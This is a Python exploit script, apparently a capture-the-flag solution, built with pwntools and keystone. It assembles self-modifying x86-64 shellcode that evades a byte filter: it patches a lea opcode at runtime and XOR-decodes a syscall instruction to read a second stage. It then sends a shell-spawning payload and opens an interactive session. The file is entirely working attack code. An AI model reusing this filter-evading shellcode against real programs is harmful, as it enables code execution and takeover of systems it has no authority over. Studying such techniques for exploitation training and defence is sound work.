# SPDX-FileCopyrightText: 2026 xtea418
#
# SPDX-License-Identifier: GPL-3.0-or-later

from __future__ import annotations

from keystone import KS_ARCH_X86, KS_MODE_64, Ks
from pwn import asm as pasm
from pwn import context, debug_shellcode, fit, p8, pause, shellcraft

context.arch = "amd64"


def asm(*args, **kwargs) -> bytes:
    """Assemble x64 assembly with keystone.

    return the assembled instructions & the count
    """

    ks = Ks(KS_ARCH_X86, KS_MODE_64)
    assembled, _count = ks.asm(*args, **kwargs, as_bytes=True)
    return assembled


def main():
    prologue = asm("xor esp, esp")  # cleanup (it would be trivial with a provided rsp)

    # stage 1 -- get rip into esp (constructr `lea rsp, [rip]`)
    sc = b""
    target = asm("lea esp, [rip]")

    # store the next 4 bytes in esi
    sc += asm("xor esi, [rip]")

    # we now use sil to construct 0x8d (the first byte for lea)
    sc += (mrow := asm("add [rip], sil"))
    byte_for_adding = mrow[0]

    sc += p8(target[0] - byte_for_adding) + target[1:]
    # stage one done, esp now holds rip

    # stage 2 -- read(stdin, rwx_page, 0x50)
    sc += asm("push rsp")
    sc += asm("pop rsi")

    sc += asm("push 0x50")
    sc += asm("pop rdx")

    sc += asm("push 0x353f")
    sc += asm("pop rbp")

    # recover syscall (0x3030 ^ 0x353f = 0x050f)
    sc += asm("xor [rip], bp")
    sc += b"\x30\x30"

    print(sc)
    print(sc.hex())
    print(len(sc), sc.replace(b"\x00", b"").isascii())

    rem = debug_shellcode(prologue + sc)

    # stage 3 -- normal shellcode
    pause()
    rem.send(fit({20: pasm(shellcraft.sh())}))

    rem.interactive()


if __name__ == "__main__":
    main()

